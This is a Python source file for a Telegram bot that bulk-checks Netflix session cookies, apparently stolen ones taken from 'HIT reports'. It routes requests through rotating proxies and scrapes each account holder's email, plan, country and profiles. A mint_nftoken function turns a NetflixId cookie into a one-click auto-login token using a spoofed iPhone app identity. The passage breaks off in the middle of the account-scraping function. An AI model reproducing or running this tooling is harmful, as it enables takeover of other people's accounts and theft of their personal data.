#!/usr/bin/env python3
"""
Netflix Cookie Checker Telegram Bot
python-telegram-bot v13 + Python 3.7

BUILD: ROOST-PREMIUM-20261208-A
Lines target: ~2695 | HTML cards + live bulk board
"""

from __future__ import print_function

import hashlib
import html as html_mod
import json
import re
import os
import io
import time
import threading
import zipfile
from datetime import datetime, timezone
import urllib.parse
from threading import Lock
from urllib.parse import urlparse, unquote

import requests
import urllib3
from urllib3.exceptions import InsecureRequestWarning
urllib3.disable_warnings(InsecureRequestWarning)
from bs4 import BeautifulSoup
from http.client import RemoteDisconnected
from requests.exceptions import ConnectionError, RequestException
from telegram.ext import Updater, CommandHandler, MessageHandler, Filters
from telegram.error import (
    NetworkError,
    TimedOut,
    RetryAfter,
    Unauthorized,
    BadRequest,
    TelegramError,
)
from pymongo import MongoClient, ReturnDocument
from pymongo.errors import PyMongoError

# ─────────────────────────────────────────────────────────────
# CONFIG
# ─────────────────────────────────────────────────────────────

# --- exact constants from harshitkamboj/Netflix-NFToken-Generator ---
NFT_API_URL = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"
NFT_QUERY_PARAMS = {
    "appVersion": "15.48.1",
    "config": '{"gamesInTrailersEnabled":"false","isTrailersEvidenceEnabled":"false","cdsMyListSortEnabled":"true","kidsBillboardEnabled":"true","addHorizontalBoxArtToVideoSummariesEnabled":"false","skOverlayTestEnabled":"false","homeFeedTestTVMovieListsEnabled":"false","baselineOnIpadEnabled":"true","trailersVideoIdLoggingFixEnabled":"true","postPlayPreviewsEnabled":"false","bypassContextualAssetsEnabled":"false","roarEnabled":"false","useSeason1AltLabelEnabled":"false","disableCDSSearchPaginationSectionKinds":["searchVideoCarousel"],"cdsSearchHorizontalPaginationEnabled":"true","searchPreQueryGamesEnabled":"true","kidsMyListEnabled":"true","billboardEnabled":"true","useCDSGalleryEnabled":"true","contentWarningEnabled":"true","videosInPopularGamesEnabled":"true","avifFormatEnabled":"false","sharksEnabled":"true"}',
    "device_type": "NFAPPL-02-",
    "esn": "NFAPPL-02-IPHONE8%3D1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "idiom": "phone",
    "iosVersion": "15.8.5",
    "isTablet": "false",
    "languages": "en-US",
    "locale": "en-US",
    "maxDeviceWidth": "375",
    "model": "saget",
    "modelType": "IPHONE8-1",
    "odpAware": "true",
    "path": '["account","token","default"]',
    "pathFormat": "graph",
    "pixelDensity": "2.0",
    "progressive": "false",
    "responseFormat": "json",
}
NFT_HEADERS = {
    "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
    "x-netflix.request.attempt": "1",
    "x-netflix.request.client.user.guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.context.profile-guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.request.routing": '{"path":"/nq/mobile/nqios/~15.48.0/user","control_tag":"iosui_argo"}',
    "x-netflix.context.app-version": "15.48.1",
    "x-netflix.argo.translated": "true",
    "x-netflix.context.form-factor": "phone",
    "x-netflix.context.sdk-version": "2012.4",
    "x-netflix.client.appversion": "15.48.1",
    "x-netflix.context.max-device-width": "375",
    "x-netflix.context.ab-tests": "",
    "x-netflix.tracing.cl.useractionid": "4DC655F2-9C3C-4343-8229-CA1B003C3053",
    "x-netflix.client.type": "argo",
    "x-netflix.client.ftl.esn": "NFAPPL-02-IPHONE8=1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "x-netflix.context.locales": "en-US",
    "x-netflix.context.top-level-uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.client.iosversion": "15.8.5",
    "accept-language": "en-US;q=1",
    "x-netflix.argo.abtests": "",
    "x-netflix.context.os-version": "15.8.5",
    "x-netflix.request.client.context": '{"appState":"foreground"}',
    "x-netflix.context.ui-flavor": "argo",
    "x-netflix.argo.nfnsm": "9",
    "x-netflix.context.pixel-density": "2.0",
    "x-netflix.request.toplevel.uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.request.client.timezoneid": "Asia/Dhaka",
}

def _load_dotenv(path=None):
    """Load KEY=VALUE from .env next to this file. Does not overwrite existing env."""
    if path is None:
        path = os.path.join(os.path.dirname(os.path.abspath(__file__)), ".env")
    if not os.path.isfile(path):
        return False
    try:
        with open(path, "r", encoding="utf-8") as fh:
            for raw in fh:
                line = raw.strip()
                if not line or line.startswith("#") or "=" not in line:
                    continue
                if line.lower().startswith("export "):
                    line = line[7:].strip()
                key, val = line.split("=", 1)
                key = key.strip()
                val = val.strip()
                if len(val) >= 2 and ((val[0] == val[-1] == '"') or (val[0] == val[-1] == "'")):
                    val = val[1:-1]
                if key and key not in os.environ:
                    os.environ[key] = val
        return True
    except Exception as exc:
        print("[!] .env read failed: {}".format(exc))
        return False


_ENV_LOADED = _load_dotenv()

BOT_TOKEN = os.environ.get("BOT_TOKEN", "").strip()
ADMIN_IDS = [int(x) for x in os.environ.get("ADMIN_IDS", "").split(",") if x.strip()]
MONGO_URI = os.environ.get("MONGO_URI", "").strip()
MONGO_DB = os.environ.get("MONGO_DB", "netflix_bot").strip()
USER_MODE = {}
BULK_LOCK = threading.Lock()
BULK_RUNNING = False
BULK_ACTIVE_USER = None
BULK_ACTIVE_CHAT = None
BULK_ACTIVE_BOT = None
BULK_ACTIVE_START = None
BULK_ACTIVE_TOTAL = 0
BULK_CANCEL_USERS = set()
BULK_QUEUE = []  # list of [bot, chat_id, bundles, user_id, queue_msg_id]

# Telegram HTML premium styling helpers (Bot API parse_mode=HTML)
PARSE_HTML = "HTML"


def h(s):
    """Escape for Telegram HTML."""
    if s is None:
        return ""
    return html_mod.escape(str(s), quote=False)


def h_bold(s):
    return "<b>{}</b>".format(h(s))


def h_code(s):
    return "<code>{}</code>".format(h(s))


def h_i(s):
    return "<i>{}</i>".format(h(s))


def h_link(label, url):
    if not url:
        return h(label)
    return '<a href="{}">{}</a>'.format(html_mod.escape(str(url), quote=True), h(label))


def premium_box(title, body_lines, footer=None):
    """Stacked card with title bar + body rows."""
    parts = [
        "┏━━━━━━━━━━━━━━━━━━━━━━",
        "┃ " + h_bold(title),
        "┗━━━━━━━━━━━━━━━━━━━━━━",
        "",
    ]
    for line in body_lines:
        parts.append(line)
    if footer:
        parts.append("")
        parts.append(h_i(footer))
    return "\n".join(parts)


def premium_ok(title, body_lines, footer=None):
    return premium_box("✅ " + title, body_lines, footer)


def premium_warn(title, body_lines, footer=None):
    return premium_box("⚠️ " + title, body_lines, footer)


def premium_err(title, body_lines, footer=None):
    return premium_box("❌ " + title, body_lines, footer)


def premium_info(title, body_lines, footer=None):
    return premium_box("✨ " + title, body_lines, footer)


def premium_progress(done, total, working, expired, errors, elapsed_s, cancelled=False, final=False):
    total = max(int(total or 0), 1)
    done = max(0, min(int(done or 0), total))
    pct = int(100.0 * done / total)
    bar_len = 12
    filled = int(round(bar_len * done / float(total)))
    bar = "█" * filled + "░" * (bar_len - filled)
    state = "DONE" if final and not cancelled else ("CANCELLED" if cancelled else "LIVE")
    lines = [
        "{}  <b>{}</b>".format(h_code("[{}]".format(bar)), h("{}%".format(pct))),
        "",
        "📌 Status   · {}".format(h_bold(state)),
        "📦 Progress · {} / {}".format(h_code(str(done)), h_code(str(total))),
        "✅ Working  · {}".format(h_code(str(working))),
        "⌛ Expired  · {}".format(h_code(str(expired))),
        "⚡ Errors   · {}".format(h_code(str(errors))),
        "⏱ Time     · {}".format(h_code("{:.1f}s".format(float(elapsed_s or 0)))),
    ]
    title = "Bulk finished" if final else "Bulk running"
    return premium_box(title, lines)


def tg_send(bot, chat_id, text, **kwargs):
    kwargs.setdefault("parse_mode", PARSE_HTML)
    kwargs.setdefault("disable_web_page_preview", True)
    return bot.send_message(chat_id=chat_id, text=text, **kwargs)


def tg_reply(update, text, **kwargs):
    kwargs.setdefault("parse_mode", PARSE_HTML)
    kwargs.setdefault("disable_web_page_preview", True)
    return update.message.reply_text(text, **kwargs)


def tg_edit(msg, text, **kwargs):
    kwargs.setdefault("parse_mode", PARSE_HTML)
    kwargs.setdefault("disable_web_page_preview", True)
    return msg.edit_text(text, **kwargs)
_CREDITS_LOCK = threading.Lock()
_MONGO_CLIENT = None
_CREDITS_COL = None
_USERS_COL = None
_ACTIVITY_COL = None

# bulk jobs per user: running flag only for messaging, not for blocking single
MAX_RETRIES = 3
REQUEST_TIMEOUT = 20

PROXY_LIST = []
PROXY_TYPE = "http"

# ─────────────────────────────────────────────────────────────
# GLOBALS
# ─────────────────────────────────────────────────────────────
LOCK = Lock()
PROXY_INDEX = 0
VALID_PROXIES = []
SEEN_FINGERPRINTS = set()


def unquote_cookie(value):
    if not value:
        return value
    try:
        return unquote(value)
    except Exception:
        return value


def decode_hex_escapes(value):
    if not value:
        return value
    value = re.sub(r"\\x([0-9A-Fa-f]{2})", lambda m: chr(int(m.group(1), 16)), value)
    value = re.sub(r"\\u([0-9A-Fa-f]{4})", lambda m: chr(int(m.group(1), 16)), value)
    return value


def extract_info(response_text):
    patterns = {
        "localizedPlanName": (
            r'"localizedPlanName"\s*:\s*\{\s*"fieldType"\s*:\s*"String"\s*,'
            r'\s*"value"\s*:\s*"([^"]+)"'
        ),
        "planName": r'"(?:planName|membershipPlan|currentPlan)"\s*:\s*"([^"]+)"',
        "emailAddress": r'"emailAddress"\s*:\s*"([^"]+)"',
        "countryOfSignup": r'"countryOfSignup"\s*:\s*"([^"]+)"',
        "memberSince": r'"memberSince"\s*:\s*"([^"]+)"',
        "profileName": r'"profileName"\s*:\s*"([^"]+)"',
        "firstName": r'"firstName"\s*:\s*"([^"]+)"',
    }
    result = {}
    for key, pattern in patterns.items():
        match = re.search(pattern, response_text)
        result[key] = decode_hex_escapes(match.group(1)) if match else None
    if not result.get("localizedPlanName") and result.get("planName"):
        result["localizedPlanName"] = result["planName"]
    return result


def cookie_fingerprint(cookies):
    parts = []
    for cookie in cookies:
        if not isinstance(cookie, dict) or "name" not in cookie or "value" not in cookie:
            continue
        domain = str(cookie.get("domain", "")).lower()
        path = str(cookie.get("path", ""))
        name = str(cookie.get("name", ""))
        value = str(cookie.get("value", ""))
        parts.append("{}\t{}\t{}\t{}".format(domain, path, name, value))
    if not parts:
        return ""
    payload = "\n".join(sorted(parts))
    return hashlib.sha256(payload.encode("utf-8")).hexdigest()


def is_netflix_account_url(url):
    parsed = urlparse(url)
    host = parsed.netloc.lower()
    path = parsed.path.rstrip("/").lower()
    return host.endswith("netflix.com") and path == "/account"


def is_netflix_login_url(url):
    parsed = urlparse(url)
    host = parsed.netloc.lower()
    path = parsed.path.rstrip("/").lower()
    return host.endswith("netflix.com") and path.endswith("/login")


def is_netflix_browse_url(url):
    parsed = urlparse(url)
    host = parsed.netloc.lower()
    path = parsed.path.rstrip("/").lower()
    return host.endswith("netflix.com") and path.startswith("/browse")


def parse_proxy_line(line, proxy_type):
    line = line.strip()
    if not line or line.startswith("#"):
        return None
    if "@" in line:
        return "{}://{}".format(proxy_type, line)
    parts = line.split(":")
    if len(parts) == 2:
        return "{}://{}:{}".format(proxy_type, parts[0], parts[1])
    if len(parts) == 4:
        host, port, user, passwd = parts
        return "{}://{}:{}@{}:{}".format(proxy_type, user, passwd, host, port)
    return None


def get_next_proxy():
    global PROXY_INDEX
    if not VALID_PROXIES:
        return None
    with LOCK:
        proxy = VALID_PROXIES[PROXY_INDEX % len(VALID_PROXIES)]
        PROXY_INDEX += 1
    return proxy


def _cookie_obj(name, value):
    return {
        "domain": ".netflix.com",
        "flag": "TRUE",
        "path": "/",
        "secure": True,
        "expiration": "0",
        "name": name,
        "value": value.strip().strip('"').strip("'"),
    }


def _extract_named_cookies(text):
    """Pull NetflixId / SecureNetflixId / nfvdid from free-form text (HIT reports etc)."""
    header_cookies = []
    flat = text.replace("\r", "\n")
    for name in ("NetflixId", "SecureNetflixId", "nfvdid"):
        # allow optional label like "Cookie: NetflixId=..." or bullet prefixes
        pattern = r"(?:^|[;\s\n•\-\*])" + name + r"=([^\s;\n\r]+)"
        m = re.search(pattern, flat, flags=re.IGNORECASE)
        if m:
            val = m.group(1).strip().strip('"').strip("'")
            # drop trailing punctuation that sometimes sticks from reports
            val = val.rstrip(".,)|\u2013\u2014")
            if val:
                header_cookies.append(_cookie_obj(name if name != "netflixid" else "NetflixId", val))
    # normalize name casing from IGNORECASE match
    fixed = []
    for c in header_cookies:
        n = c["name"]
        if n.lower() == "netflixid":
            c["name"] = "NetflixId"
        elif n.lower() == "securenetflixid":
            c["name"] = "SecureNetflixId"
        elif n.lower() == "nfvdid":
            c["name"] = "nfvdid"
        fixed.append(c)
    return fixed


def load_cookies(data):
    if isinstance(data, (bytes, bytearray)):
        text = data.decode("utf-8", errors="ignore")
    else:
        text = str(data)
    text = text.strip()

    try:
        cookies = json.loads(text)
        if isinstance(cookies, list):
            return cookies
        if isinstance(cookies, dict) and "cookies" in cookies:
            return cookies["cookies"]
    except Exception:
        pass

    flat = text.replace("\r", "\n")

    # Cookie-header / key=value / HIT-report "• Cookie: NetflixId=..."
    header_cookies = _extract_named_cookies(flat)
    if header_cookies and any(c["name"] == "NetflixId" for c in header_cookies):
        return header_cookies

    cookies = []
    for line in flat.splitlines():
        line = str(line).strip()
        if not line or line.startswith("#"):
            continue
        if " |" in line:
            line = line.split(" |")[0].strip()
        # strip common report labels
        line2 = re.sub(
            r"^(?:[•\-\*]?\s*)?(?:Cookie|Netflix\s*Cookie)\s*:\s*",
            "",
            line,
            flags=re.IGNORECASE,
        ).strip()
        # single-line name=value
        if re.match(r"^(NetflixId|SecureNetflixId|nfvdid)=", line2, flags=re.IGNORECASE):
            name, value = line2.split("=", 1)
            name = name.strip()
            if name.lower() == "netflixid":
                name = "NetflixId"
            elif name.lower() == "securenetflixid":
                name = "SecureNetflixId"
            cookies.append(_cookie_obj(name, value))
            continue
        if "\t" in line:
            fields = line.split("\t")
        else:
            # netscape is 7 fields; value is the rest after name
            parts = line.split()
            if len(parts) >= 7:
                fields = parts[:6] + [" ".join(parts[6:])]
            else:
                fields = parts
        if len(fields) >= 7:
            cookies.append({
                "domain": fields[0].replace("www", ""),
                "flag": fields[1],
                "path": fields[2],
                "secure": str(fields[3]).upper() == "TRUE",
                "expiration": fields[4],
                "name": fields[5],
                "value": fields[6],
            })
    return cookies if cookies else None


def cookie_header(cookies, decode):
    wanted = {}
    for cookie in cookies:
        name = cookie.get("name")
        value = cookie.get("value")
        if name in ("NetflixId", "SecureNetflixId") and value:
            wanted[name] = unquote_cookie(value) if decode else value
    if "NetflixId" not in wanted:
        return None
    return "; ".join(
        "{}={}".format(name, wanted[name])
        for name in ("NetflixId", "SecureNetflixId")
        if name in wanted
    )


def _token_from_payload(data):
    if not isinstance(data, dict):
        return None
    node = (data.get("data") or {}).get("createAutoLoginToken")
    if isinstance(node, str) and node and not node.startswith("v%3D") and not node.startswith("v=3"):
        return node
    if isinstance(node, dict):
        for key in ("token", "value", "nftoken"):
            val = node.get(key)
            if isinstance(val, str) and val and not val.startswith("v%3D") and not val.startswith("v=3"):
                return val
    ios = (
        (((data.get("value") or {}).get("account") or {}).get("token") or {}).get("default")
        or {}
    )
    if isinstance(ios, dict):
        val = ios.get("token")
        if isinstance(val, str) and val and not val.startswith("v%3D") and not val.startswith("v=3"):
            return val
    return None


IOS_API_URL = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"
IOS_QUERY_PARAMS = {
    "appVersion": "15.48.1",
    "config": (
        '{"gamesInTrailersEnabled":"false","isTrailersEvidenceEnabled":"false",'
        '"cdsMyListSortEnabled":"true","kidsBillboardEnabled":"true",'
        '"addHorizontalBoxArtToVideoSummariesEnabled":"false","skOverlayTestEnabled":"false",'
        '"homeFeedTestTVMovieListsEnabled":"false","baselineOnIpadEnabled":"true",'
        '"trailersVideoIdLoggingFixEnabled":"true","postPlayPreviewsEnabled":"false",'
        '"bypassContextualAssetsEnabled":"false","roarEnabled":"false",'
        '"useSeason1AltLabelEnabled":"false",'
        '"disableCDSSearchPaginationSectionKinds":["searchVideoCarousel"],'
        '"cdsSearchHorizontalPaginationEnabled":"true","searchPreQueryGamesEnabled":"true",'
        '"kidsMyListEnabled":"true","billboardEnabled":"true","useCDSGalleryEnabled":"true",'
        '"contentWarningEnabled":"true","videosInPopularGamesEnabled":"true",'
        '"avifFormatEnabled":"false","sharksEnabled":"true"}'
    ),
    "device_type": "NFAPPL-02-",
    "esn": (
        "NFAPPL-02-IPHONE8=1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78L"
        "MD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200"
    ),
    "idiom": "phone",
    "iosVersion": "15.8.5",
    "isTablet": "false",
    "languages": "en-US",
    "locale": "en-US",
    "maxDeviceWidth": "375",
    "model": "saget",
    "modelType": "IPHONE8-1",
    "odpAware": "true",
    "path": '["account","token","default"]',
    "pathFormat": "graph",
    "pixelDensity": "2.0",
    "progressive": "false",
    "responseFormat": "json",
}
IOS_HEADERS = {
    "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
    "x-netflix.request.attempt": "1",
    "x-netflix.request.client.user.guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.context.profile-guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.request.routing": (
        '{"path":"/nq/mobile/nqios/~15.48.0/user","control_tag":"iosui_argo"}'
    ),
    "x-netflix.context.app-version": "15.48.1",
    "x-netflix.argo.translated": "true",
    "x-netflix.context.form-factor": "phone",
    "x-netflix.context.sdk-version": "2012.4",
    "x-netflix.client.appversion": "15.48.1",
    "x-netflix.context.max-device-width": "375",
    "x-netflix.client.type": "argo",
    "x-netflix.client.ftl.esn": (
        "NFAPPL-02-IPHONE8=1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78L"
        "MD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200"
    ),
    "x-netflix.context.locales": "en-US",
    "x-netflix.client.iosversion": "15.8.5",
    "accept-language": "en-US;q=1",
    "x-netflix.context.os-version": "15.8.5",
    "x-netflix.request.client.context": '{"appState":"foreground"}',
    "x-netflix.context.ui-flavor": "argo",
    "x-netflix.context.pixel-density": "2.0",
    "x-netflix.request.client.timezoneid": "Asia/Singapore",
}



def cookies_to_netscape(cookies):
    lines = ["# Netscape HTTP Cookie File"]
    for c in cookies or []:
        name = str(c.get("name") or "")
        value = str(c.get("value") or "")
        if not name:
            continue
        domain = str(c.get("domain") or ".netflix.com")
        if not domain.startswith("."):
            domain = "." + domain.lstrip(".")
        path_v = str(c.get("path") or "/")
        secure = "TRUE" if c.get("secure") else "FALSE"
        exp = str(c.get("expiration") or "0")
        lines.append("\t".join([domain, "TRUE", path_v, secure, exp, name, value]))
    return "\n".join(lines) + "\n"

def mint_nftoken(cookies):
    """Exact create_nftoken from harshitkamboj/Netflix-Cookie-Checker."""
    netflix_id = None
    for c in cookies or []:
        if str(c.get("name") or "") == "NetflixId":
            netflix_id = str(c.get("value") or "")
            break
    if not netflix_id:
        raise ValueError("Missing required cookies for NFToken")

    # try raw value and url-unquoted value (both appear in the wild)
    id_variants = []
    for candidate in (netflix_id, urllib.parse.unquote(netflix_id)):
        if candidate and candidate not in id_variants:
            id_variants.append(candidate)

    last = "Token missing in response"
    for nid in id_variants:
        headers = dict(NFT_HEADERS)
        headers["Cookie"] = "NetflixId=" + nid
        try:
            response = requests.get(
                NFT_API_URL,
                params=NFT_QUERY_PARAMS,
                headers=headers,
                timeout=REQUEST_TIMEOUT,
                verify=False,
            )
            if response.status_code != 200:
                last = "NFToken API status {}".format(response.status_code)
                continue
            data = response.json()
            token_data = (
                (((data.get("value") or {}).get("account") or {}).get("token") or {}).get("default")
                or {}
            )
            token = token_data.get("token") if isinstance(token_data, dict) else None
            if isinstance(token, str) and token.strip():
                # strip accidental whitespace / escapes like harshit decode
                token = token.strip().replace("\\/", "/")
                return token
            last = "Token missing in response"
        except Exception as exc:
            last = str(exc)
            continue
    raise ValueError(last)


def verify_nftoken_login(token):
    """Hit PC link once; return True if NetflixId cookie is set."""
    if not token:
        return False, "no token"
    url = "https://netflix.com/?nftoken=" + token
    try:
        session = requests.Session()
        response = session.get(
            url,
            headers={
                "User-Agent": (
                    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                    "AppleWebKit/537.36 (KHTML, like Gecko) "
                    "Chrome/120.0.0.0 Safari/537.36"
                ),
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            },
            timeout=REQUEST_TIMEOUT,
            verify=False,
            allow_redirects=True,
        )
        has_nf = any(c.name == "NetflixId" for c in session.cookies)
        final = response.url or ""
        logged = has_nf and "/login" not in final.lower()
        return logged, final[:80]
    except Exception as exc:
        return False, str(exc)




def _first_str(text, patterns):
    for pat in patterns:
        m = re.search(pat, text, re.I)
        if m:
            return m.group(1).strip()
    return None


def _first_bool(text, patterns):
    for pat in patterns:
        m = re.search(pat, text, re.I)
        if m:
            val = m.group(1).strip().lower()
            if val in ("true", "1", "yes"):
                return True
            if val in ("false", "0", "no"):
                return False
    return None


def check_single_cookie(cookies):
    session = requests.Session()
    session.trust_env = False
    session.headers.update({
        "Accept-Encoding": "identity",
        "User-Agent": (
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
            "AppleWebKit/537.36 (KHTML, like Gecko) "
            "Chrome/120.0.0.0 Safari/537.36"
        ),
    })

    for cookie in cookies:
        try:
            name = cookie.get("name")
            value = cookie.get("value")
            if name and value:
                try:
                    val = unquote_cookie(value)
                    # requests cookie jar is latin-1; strip non-latin1 junk
                    val = val.encode("latin-1", errors="ignore").decode("latin-1")
                    name_s = str(name).encode("latin-1", errors="ignore").decode("latin-1")
                    if name_s and val:
                        session.cookies.set(name_s, val, domain=".netflix.com")
                except Exception:
                    pass
        except Exception:
            pass

    proxy = get_next_proxy()
    if proxy:
        session.proxies.update({"http": proxy, "https": proxy})

    for attempt in range(MAX_RETRIES):
        try:
            request_proxies = dict(session.proxies) if VALID_PROXIES else None

            account_resp = session.get(
                "https://www.netflix.com/YourAccount",
                timeout=REQUEST_TIMEOUT,
                allow_redirects=True,
                proxies=request_proxies,
            )
            account_resp.raise_for_status()

            if not is_netflix_account_url(account_resp.url):
                reason = (
                    "redirected to login"
                    if is_netflix_login_url(account_resp.url)
                    else "ended at {}".format(account_resp.url)
                )
                return {"status": "expired", "message": reason}

            browse_resp = session.get(
                "https://www.netflix.com/browse",
                timeout=REQUEST_TIMEOUT,
                allow_redirects=True,
                proxies=request_proxies,
            )
            browse_resp.raise_for_status()
            if not is_netflix_browse_url(browse_resp.url):
                return {"status": "expired", "message": "browse redirected"}

            text = account_resp.text
            info = extract_info(text)

            membership = "UNKNOWN"
            status_match = re.search(
                r'"(?:membershipStatus|currentMembershipStatus)"\s*:\s*"([A-Z_]+)"',
                text,
            )
            if status_match:
                membership = status_match.group(1)

            plan = info.get("localizedPlanName") or "Unknown"
            email = info.get("emailAddress") or "Unknown"
            country = info.get("countryOfSignup") or "Unknown"
            member_since = info.get("memberSince") or "Unknown"
            name = info.get("profileName") or info.get("firstName") or "Unknown"

            # search account + browse HTML together
            page = text + "\n" + (browse_resp.text or "")

            video_quality = _first_str(page, [
                r'videoQuality"\s*:\s*\{\s*"fieldType"\s*:\s*"String"\s*,\s*"value"\s*:\s*"([^"]+)"',
                r'"(?:videoQuality|maxVideoQuality|videoQualityLabel)"\s*:\s*"([^"]+)"',
                r'"maxVideoResolution"\s*:\s*"([^"]+)"',
                r'"quality"\s*:\s*"((?:UHD|HD|SD|HD720p|HD1080p|4K)[^"]*)"',
            ]) or "Unknown"
            max_streams = _first_str(page, [
                r'maxStreams"\s*:\s*\{\s*"fieldType"\s*:\s*"Numeric"\s*,\s*"value"\s*:\s*([^,}]+)',
                r'"(?:maxStreams|streamLimit|streams)"\s*:\s*"?(\d+)"?',
            ]) or "?"
            # map common plan names to streams/quality when page omits them
            plan_l = (plan or "").lower()
            if max_streams == "?":
                if "premium" in plan_l or "premium" in page.lower()[:5000]:
                    max_streams = "4"
                elif "standard" in plan_l:
                    max_streams = "2"
                elif "basic" in plan_l or "mobile" in plan_l or "ads" in plan_l:
                    max_streams = "1"
            if video_quality == "Unknown":
                if "premium" in plan_l or "uhd" in plan_l or "4k" in plan_l:
                    video_quality = "UHD"
                elif "standard" in plan_l:
                    video_quality = "HD"
                elif "mobile" in plan_l:
                    video_quality = "SD"
                elif "basic" in plan_l:
                    video_quality = "HD720p"

            # profiles: count unique profileName / Profile typename names
            profile_names = []
            for pat in (
                r'"profileName"\s*:\s*"([^"]+)"',
                r'"profileName"\s*:\s*\{\s*"fieldType"\s*:\s*"String"\s*,\s*"value"\s*:\s*"([^"]+)"',
                r'"__typename"\s*:\s*"Profile"[^}]{0,400}"name"\s*:\s*"([^"]+)"',
            ):
                for found in re.findall(pat, page):
                    if found and found not in profile_names:
                        profile_names.append(found)
            for m in re.finditer(r'"__typename"\s*:\s*"Profile"', page):
                snippet = page[m.start(): m.start() + 1200]
                nm = re.search(r'"(?:name|profileName)"\s*:\s*"([^"]+)"', snippet)
                if nm and nm.group(1) not in profile_names:
                    profile_names.append(nm.group(1))
            profiles = str(len(profile_names)) if profile_names else "?"

            household_active = _first_bool(page, [
                r'"isHouseholdActive"\s*:\s*(true|false)',
                r'"householdActive"\s*:\s*(true|false)',
                r'"isInHousehold"\s*:\s*(true|false)',
                r'"household"\s*:\s*\{[^}]{0,200}"isActive"\s*:\s*(true|false)',
            ])
            playback_allowed = _first_bool(page, [
                r'"playbackAllowed"\s*:\s*(true|false)',
                r'"isPlaybackEnabled"\s*:\s*(true|false)',
                r'"canPlay"\s*:\s*(true|false)',
                r'"isStreamingEnabled"\s*:\s*(true|false)',
            ])
            has_service = _first_bool(page, [
                r'"hasService"\s*:\s*(true|false)',
                r'"isSubscriber"\s*:\s*(true|false)',
                r'"hasActiveSubscription"\s*:\s*(true|false)',
            ])
            if has_service is None and membership == "CURRENT_MEMBER":
                has_service = True
            paused = _first_bool(page, [
                r'"isPaused"\s*:\s*(true|false)',
                r'"paused"\s*:\s*(true|false)',
                r'"membershipPaused"\s*:\s*(true|false)',
                r'"isMembershipPaused"\s*:\s*(true|false)',
            ])
            pending_pause = _first_bool(page, [
                r'"pendingPause"\s*:\s*(true|false)',
                r'"isPendingPause"\s*:\s*(true|false)',
                r'"pausePending"\s*:\s*(true|false)',
            ])
            on_hold = _first_bool(page, [
                r'"holdStatus"\s*:\s*(true|false)',
                r'"isUserOnHold"\s*:\s*(true|false)',
                r'"isOnHold"\s*:\s*(true|false)',
                r'"pastDue"\s*:\s*(true|false)',
                r'"isPastDue"\s*:\s*(true|false)',
            ])
            account_owner = _first_bool(page, [
                r'"isAccountOwner"\s*:\s*(true|false)',
                r'"accountOwner"\s*:\s*(true|false)',
                r'"isPrimary"\s*:\s*(true|false)',
                r'"isPrimaryProfile"\s*:\s*(true|false)',
            ])
            ads_plan = _first_bool(page, [
                r'"isAdsPlan"\s*:\s*(true|false)',
                r'"hasAds"\s*:\s*(true|false)',
                r'"adsPlan"\s*:\s*(true|false)',
                r'"withAds"\s*:\s*(true|false)',
                r'"planHasAds"\s*:\s*(true|false)',
            ])
            free_trial = _first_bool(page, [
                r'"isFreeTrial"\s*:\s*(true|false)',
                r'"freeTrial"\s*:\s*(true|false)',
                r'"inFreeTrial"\s*:\s*(true|false)',
                r'"isTrial"\s*:\s*(true|false)',
            ])
            partner_billed = _first_bool(page, [
                r'"isPartnerBilled"\s*:\s*(true|false)',
                r'"partnerBilled"\s*:\s*(true|false)',
                r'"isPartner"\s*:\s*(true|false)',
            ])
            password_status = _first_str(page, [
                r'"passwordStatus"\s*:\s*"([^"]+)"',
                r'"passwordState"\s*:\s*"([^"]+)"',
                r'"credentialStatus"\s*:\s*"([^"]+)"',
            ])
            credits_remaining = _first_str(page, [
                r'"creditsRemaining"\s*:\s*"?(\d+)"?',
                r'"giftCreditBalance"\s*:\s*"?(\d+)"?',
                r'"creditBalance"\s*:\s*"?(\d+)"?',
            ])

            # Extra members: real slot count only (never force "1")
            combined_page = page
            em_page = ""
            try:
                em_resp = session.get(
                    "https://www.netflix.com/accountowner/addextramember",
                    allow_redirects=True,
                    timeout=REQUEST_TIMEOUT,
                    proxies=request_proxies,
                )
                if em_resp.status_code in (200, 302) and not is_netflix_login_url(em_resp.url or ""):
                    em_page = em_resp.text or ""
                    combined_page = page + "\n" + em_page
            except Exception:
                pass

            # available / remaining slots (prefer remaining)
            extra_member_slots = _first_str(combined_page, [
                r'"availableExtraMemberSlots"\s*:\s*"?(\d+)"?',
                r'"remainingExtraMemberSlots"\s*:\s*"?(\d+)"?',
                r'"extraMembersRemaining"\s*:\s*"?(\d+)"?',
                r'"slotsRemaining"\s*:\s*"?(\d+)"?',
                r'"extraMemberSlotsRemaining"\s*:\s*"?(\d+)"?',
            ])
            used_slots = _first_str(combined_page, [
                r'"usedExtraMemberSlots"\s*:\s*"?(\d+)"?',
                r'"currentExtraMembers"\s*:\s*"?(\d+)"?',
                r'"activeExtraMembers"\s*:\s*"?(\d+)"?',
                r'"extraMemberCount"\s*:\s*"?(\d+)"?',
                r'"numberOfExtraMembers"\s*:\s*"?(\d+)"?',
            ])
            max_em = _first_str(combined_page, [
